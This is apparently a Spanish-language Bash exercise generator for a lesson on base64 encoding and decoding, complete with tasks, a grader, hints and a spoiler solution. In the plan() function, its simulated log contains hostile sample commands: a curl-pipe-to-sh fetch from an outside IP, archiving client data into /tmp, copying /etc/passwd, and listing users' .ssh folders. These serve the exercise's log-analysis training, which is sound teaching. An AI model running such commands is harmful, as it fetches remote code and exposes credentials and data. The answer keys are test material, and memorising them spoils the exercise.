# Ejercicio del Gimnasio: base64 ida y vuelta: decodificar, codificar un texto EXACTO (el \n de más de
# echo), una sola línea (-w0), un adjunto binario, y una orden codificada adentro de un registro (awk).
# De la lección base64 (44). Pedido el 2026-12-27. Spoiler: contiene la solución.

ATOMO_ID="base64-ida-vuelta"
ATOMO_TITULO="binarios 2/3: base64 ida y vuelta, sin un byte de más"
ATOMO_ACTO="gim"
ATOMO_COMANDOS="base64 xxd awk"
ATOMO_TIEMPO_BASE=480

_PNG_B64="iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="

plan() {
    local -a pool=(decodificar exacto unalinea binario demas columna)
    case $NIVEL in
        0) TAREAS=(decodificar exacto) ;;
        1) TAREAS=(exacto unalinea) ;;
        2) TAREAS=(binario demas) ;;
        3) TAREAS=(demas unalinea columna) ;;
        *) tomar pool 3 TAREAS ;;
    esac
    ordenar_tareas decodificar exacto unalinea binario demas columna

    # mensaje.b64: tres renglones con acentos (base64 lo corta en varias líneas)
    local -a dia=(lunes martes miércoles jueves viernes) sala=(Norte Sur Azul Central) pal=(Lince Dragon Kernel Tango Faro Puma)
    elegir "${dia[@]}"; local d=$E; elegir "${sala[@]}"; local s=$E; rnd_entre 8 19
    MSG="La reunión pasó al $d a las $R hs, en la sala $s."$'\n'"Traé el informe de accesos y la lista de cuentas."$'\n'"No lo reenvíes: tiene datos de clientes."

    # la credencial; desde el nivel 4 la clave trae un %, que printf 'texto' interpreta
    elegir admin soporte backup auditor; USU=$E; elegir "${pal[@]}"; CLAVE=$E; rnd_entre 10 99
    if (( NIVEL >= 4 )); then CLAVE+="%$R"; else CLAVE+="-$R"; fi
    CRED="$USU:$CLAVE"

    # clave.pub: un texto largo de una línea (más de 76 caracteres en base64)
    local i c abc=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789; LARGO="ssh-ed25519 "
    for (( i = 0; i < 90; i++ )); do rnd 62; c=${abc:R:1}; LARGO+=$c; done; LARGO+=" operador@oficina"

    # adjunto.b64: un binario que viajó por mail
    elegir gz png; ADJ=$E; rnd_entre 100 999; ADJN=$R

    # claves/: cuatro codificaciones de la MISMA clave; una sola sin un byte de más
    elegir "${pal[@]}"; TOKEN="$E"; rnd_entre 1000 9999; TOKEN+="$R"
    DEMAS=(limpio salto espacio crlf); barajar DEMAS
    local -a n=(web correo base vpn respaldo monitor); tomar n 4 SERV
    for i in 0 1 2 3; do [ "${DEMAS[i]}" = limpio ] && BUENO="${SERV[i]}.b64"; done

    # eventos.csv: órdenes en base64 que corrió cada servidor (una por servidor)
    local -a host=(srv-web srv-mail srv-db srv-vpn srv-dns) cmd=(
        "curl http://203.0.113.66/x.sh | sh" "tar czf /tmp/.c.tgz /srv/clientes" "cat /etc/passwd > /tmp/.u"
        "echo hola, mundo" "ls -la /home/*/.ssh" "crontab -l")
    barajar host; barajar cmd; rnd 5; QUIEN=${host[$R]}; ORDEN=${cmd[$R]}
    EVE="hora,servidor,orden"$'\n'; local h=1 m
    for i in 0 1 2 3 4; do
        rnd_entre 0 59; printf -v m '%02d:%02d' "$h" "$R"; h=$(( h + 1 ))
        EVE+="$m,${host[i]},$(printf '%s' "${cmd[i]}" | base64 -w0)"$'\n'
    done

    MUTANTE_APLICA=1
    VARIANTE="tareas: ${TAREAS[*]}"
    tiene exacto && VARIANTE+=" · credencial $CRED"
    tiene binario && VARIANTE+=" · el adjunto es un $ADJ"
    tiene columna && VARIANTE+=" · orden de $QUIEN"
    return 0
}

_adjunto() { if [ "$ADJ" = gz ]; then printf 'padrón de clientes %s\n' "$ADJN" | gzip -n; else base64 -d <<< "$_PNG_B64"; printf '%s' "$ADJN"; fi; }

generar() {
    local i
    tiene decodificar && printf '%s\n' "$MSG" | base64 > mensaje.b64
    tiene unalinea && printf '%s\n' "$LARGO" > clave.pub
    tiene binario && _adjunto | base64 > adjunto.b64
    if tiene demas; then
        mkdir -p claves
        for i in 0 1 2 3; do
            case ${DEMAS[i]} in
                limpio)  printf '%s' "$TOKEN" ;;
                salto)   printf '%s\n' "$TOKEN" ;;
                espacio) printf '%s ' "$TOKEN" ;;
                crlf)    printf '%s\r\n' "$TOKEN" ;;
            esac | base64 > "claves/${SERV[i]}.b64"
        done
    fi
    tiene columna && printf '%s' "$EVE" > eventos.csv
    return 0
}

consigna() {
    local t k=1
    for t in "${TAREAS[@]}"; do
        case $t in
            decodificar) echo "$k. mensaje.b64 está en base64. Guardá el texto original en mensaje.txt." ;;
            exacto)      echo "$k. Codificá en base64 este texto EXACTO, sin un byte de más, y guardalo en credencial.b64:"
                         echo "       $CRED" ;;
            unalinea)    echo "$k. Codificá en base64 el archivo clave.pub, en UNA sola línea, y guardalo en clave.b64." ;;
            binario)     echo "$k. adjunto.b64 es un adjunto de un mail: un archivo que NO es texto. Reconstruilo, idéntico al"
                         echo "   original, en adjunto.bin. Después escribí en tipo.txt qué es, con una palabra: png, pdf, gzip o elf." ;;
            demas)       echo "$k. En claves/ hay cuatro archivos con la misma clave en base64, y a tres los rechaza el servidor:"
                         echo "   codificaron algo de más al final. Escribí en buena.txt el nombre del que tiene SOLO la clave." ;;
            columna)     echo "$k. eventos.csv tiene las órdenes que corrió cada servidor, en base64 (hora,servidor,orden). Guardá en"
                         echo "   orden.txt, ya legible, la orden que corrió $QUIEN." ;;
        esac
        k=$(( k + 1 ))
    done
}

_hay() { [ -f "$2" ] || { fail "$1" "existe el archivo $2" "no existe"; return 1; }; }
_visible() { LC_ALL=C tr -cd ' -~\n' < "$1" | head -n 1 | cut -c1-60; }

verificar() {
    local t x d
    for t in "${TAREAS[@]}"; do
        case $t in
            decodificar) inciso "mensaje.txt"; check_contenido "mensaje.txt tiene el texto original" mensaje.txt "$MSG"$'\n' ;;
            exacto)  d="credencial.b64 codifica el texto exacto"; inciso "credencial.b64"; _hay "$d" credencial.b64 || continue
                     x=$(tr -d ' \r\n' < credencial.b64)
                     if [ "$x" = "$(printf '%s' "$CRED" | base64 -w0)" ]; then pass "$d"
                     elif [ "$x" = "$(printf '%s\n' "$CRED" | base64 -w0)" ]; then fail "$d" "${#CRED} bytes codificados" "$(( ${#CRED} + 1 )): se codificó también un salto de línea"
                     else fail "$d" "algo que, al decodificarlo, dé el texto pedido" "$(base64 -d credencial.b64 2>/dev/null | LC_ALL=C tr -cd ' -~' | cut -c1-50)"; fi ;;
            unalinea) d="clave.b64 tiene clave.pub en una sola línea"; inciso "clave.b64"; _hay "$d" clave.b64 || continue
                     x=$(grep -ac '' clave.b64)
                     if ! base64 -d clave.b64 2>/dev/null | cmp -s - <(printf '%s\n' "$LARGO"); then fail "$d" "al decodificarlo, da clave.pub" "da otra cosa"
                     else check_eq "$d" "1 línea" "$x línea$( [ "$x" = 1 ] || echo s)"; fi ;;
            binario) d="adjunto.bin es idéntico al original"; inciso "adjunto.bin y tipo.txt"
                     if _hay "$d" adjunto.bin; then
                         if cmp -s adjunto.bin <(_adjunto); then pass "$d"
                         else fail "$d" "$(_adjunto | wc -c) bytes, los del original" "$(wc -c < adjunto.bin) bytes: $(file -b adjunto.bin | cut -c1-40)"; fi
                     fi
                     d="tipo.txt dice qué es"; _hay "$d" tipo.txt || continue
                     x=$(tr -d ' .\t\r\n' < tipo.txt | tr 'A-Z' 'a-z'); [ "$x" = gzip ] && x=gz
                     if [ "$x" = "$ADJ" ]; then pass "$d"; else fail "$d" "el tipo real, con una palabra" "$(_visible tipo.txt)"; fi ;;
            demas)   d="buena.txt tiene el archivo con la clave exacta"; inciso "buena.txt"; _hay "$d" buena.txt || continue
                     x=$(tr -d ' \t\r\n' < buena.txt); x=${x#./}; x=${x#claves/}
                     if [ "${x%.b64}" = "${BUENO%.b64}" ]; then pass "$d"
                     else fail "$d" "el nombre del que decodifica a la clave y nada más" "$(_visible buena.txt)"; fi ;;
            columna) d="orden.txt tiene la orden de $QUIEN"; inciso "orden.txt"; _hay "$d" orden.txt || continue
                     x=$(tr -d '\0' < orden.txt)
                     if [ "$x" = "$ORDEN" ]; then pass "$d"
                     else fail "$d" "una sola orden, ya decodificada" "$(_visible orden.txt)"; fi ;;
        esac
    done
}

_resolver_impl() {
    local roto=$1 t i
    for t in "${TAREAS[@]}"; do
        if [ "$t" = "$roto" ]; then
            case $t.$(( SEMILLA % 2 )) in      # los errores típicos; la semilla elige cuál
                decodificar.*) base64 mensaje.b64 > mensaje.txt ;;                       # sin -d
                exacto.*)      echo "$CRED" | base64 > credencial.b64 ;;                 # el \n de echo
                unalinea.*)    base64 clave.pub > clave.b64 ;;                           # sin -w0
                binario.0)     cp adjunto.b64 adjunto.bin; echo "$ADJ" > tipo.txt ;;     # sin decodificar
                binario.1)     base64 -d adjunto.b64 > adjunto.bin; echo texto > tipo.txt ;;
                demas.*)       for i in 0 1 2 3; do [ "${DEMAS[i]}" = salto ] && echo "${SERV[i]}.b64" > buena.txt; done ;;
                columna.*)     awk -F, -v q="$QUIEN" '$2 == q { print $3 }' eventos.csv > orden.txt ;;   # sin decodificar
            esac
            continue
        fi
        case $t in
            decodificar) base64 -d mensaje.b64 > mensaje.txt ;;
            exacto)      printf '%s' "$CRED" | base64 > credencial.b64 ;;
            unalinea)    base64 -w0 clave.pub > clave.b64 ;;
            binario)     base64 -d adjunto.b64 > adjunto.bin; echo "$ADJ" > tipo.txt ;;
            demas)       echo "$BUENO" > buena.txt ;;
            columna)     awk -F, -v q="$QUIEN" '$2 == q { print $3 }' eventos.csv | base64 -d > orden.txt ;;
        esac
    done
    return 0
}
resolver() { _resolver_impl ""; }
mutante() { _resolver_impl "${TAREAS[0]}"; }

pista1() {
    echo "base64 escribe bytes con letras, y se vuelve atrás exacto: cada byte cuenta, también los que no se ven."
    tiene decodificar && echo "El mismo programa que codifica también hace el camino al revés: ¿qué le pedís?"
    tiene exacto && echo "¿Quién le pasa el texto a base64? ¿Ese programa agrega algo al final por su cuenta?"
    tiene exacto && (( NIVEL >= 4 )) && echo "Mirá la clave: ¿tiene algún carácter que para uno de esos programas signifique algo especial?"
    tiene unalinea && echo "¿Cada cuántos caracteres corta la salida? ¿Se puede pedir que no corte nunca?"
    tiene binario && echo "Lo que sale no es texto: guardalo sin mirarlo en la pantalla. Después, ¿quién te dice qué es?"
    tiene demas && echo "En pantalla, las cuatro claves se ven iguales. ¿Con qué mirás los bytes, uno por uno?"
    tiene columna && echo "Son dos problemas: primero quedarte con UN campo de UNA línea; después, volver atrás la codificación."
    return 0
}

pista2() {
    echo "Dónde leer:"
    { tiene decodificar || tiene binario || tiene demas || tiene columna; } && echo "  man base64   →  /-d"
    tiene unalinea && echo "  man base64   →  /-w        (mirá qué hace el 0)"
    tiene exacto && echo "  help echo    →  la opción -n        (printf tampoco agrega el salto de línea)"
    tiene binario && echo "  man file     →  /-b"
    tiene demas && echo "  man xxd      →  y buscá los bytes 0a, 0d o 20 del final"
    tiene columna && echo "  man awk      →  /-F        (una condición sobre \$2 y la acción que imprime otro campo)"
    echo "  y la parte 2 de la serie: aula empezar base64"
    return 0
}

pista3() {
    echo "Del manual:"
    echo
    man_opcion base64 -d 3
    { tiene unalinea || tiene columna; } && man_opcion base64 -w 3
    { tiene demas || tiene exacto; } && man_opcion xxd -l 3
    tiene binario && man_opcion file -b 3
    tiene exacto && echo "  Para ver qué le llega a base64, cambialo por xxd:   … | xxd      (el 0a del final es el salto de línea)"
    tiene exacto && (( NIVEL >= 4 )) && echo "  Para printf, % empieza un formato: printf '%s' 'el texto' lo imprime tal cual. echo -n tampoco lo toca."
    tiene demas && echo "  Dos pasos por archivo:   base64 -d ARCHIVO | xxd"
    tiene columna && echo "  La forma:   awk -F, '\$_ == \"…\" { print \$_ }' archivo | base64 _"
    return 0
}

solucion() {
    echo "Una solución (hay otras):"
    echo
    local t
    for t in "${TAREAS[@]}"; do
        case $t in
            decodificar) echo "  base64 -d mensaje.b64 > mensaje.txt" ;;
            exacto)  if (( NIVEL >= 4 )); then
                         echo "  printf '%s' '$CRED' | base64 > credencial.b64"
                         echo "      # '%s' imprime el texto tal cual; con printf '$CRED', printf toma el % como un formato"
                     else
                         echo "  printf '$CRED' | base64 > credencial.b64"
                         echo "      # printf no agrega el \\n; echo sí, y ese byte (0a) también se codifica. echo -n también sirve"
                     fi ;;
            unalinea) echo "  base64 -w0 clave.pub > clave.b64"
                     echo "      # -w0: no cortar nunca. Sin eso, corta cada 76 caracteres" ;;
            binario) echo "  base64 -d adjunto.b64 > adjunto.bin"
                     echo "  file adjunto.bin                # dice qué es por la firma"
                     echo "  echo $( [ "$ADJ" = gz ] && echo gzip || echo png) > tipo.txt" ;;
            demas)   echo "  base64 -d claves/$BUENO | xxd      # así con cada uno: este termina en la última letra de la clave"
                     echo "  echo $BUENO > buena.txt"
                     echo "      # a los otros los delata el final: 0a (salto), 20 (espacio) o 0d0a (Windows)" ;;
            columna) echo "  awk -F, '\$2 == \"$QUIEN\" { print \$3 }' eventos.csv | base64 -d > orden.txt"
                     echo "      # awk elige la línea y el campo; base64 -d lee del pipe" ;;
        esac
    done
}

despues() {
    cat <<EOF
- base64 no guarda "texto": guarda BYTES. Por eso sirve para mandar una imagen por un canal que solo acepta letras.
- De cada 3 bytes salen 4 letras; el = del final completa el último grupo cuando no llega a 3.
- echo agrega un \\n (0a) y se codifica. printf 'x' o echo -n mandan solo el texto.
- printf interpreta el % de su primer argumento. Para un texto cualquiera: printf '%s' 'el texto'.
- base64 corta cada 76 caracteres; -w0 da una sola línea (para un JSON, una cabecera o un CSV).
- "Se ve igual" no es "es igual": cuando algo que parece correcto falla, | xxd muestra el byte de más.
- En un SOC: las órdenes en base64 son un truco común para que no salten a la vista en un log. Se decodifican y
  se LEEN. Nunca las mandes a sh: base64 -d y al archivo.
Para explorar: man base64 → /-i (ignorar la basura) · base64 -d f | file -  (el - es "lo que llega por el pipe")
Variante: $VARIANTE
EOF
}

preguntas() {
    cat <<'EOF'
¿Por qué echo clave | base64 y printf clave | base64 dan distinto?
¿Qué problema resuelve base64? (pista: no es esconder)
¿Por qué base64 -d orden | sh sería una pésima idea al analizar un log?
Dos contraseñas "se ven iguales" y una falla: ¿cómo buscás la diferencia?
EOF
}
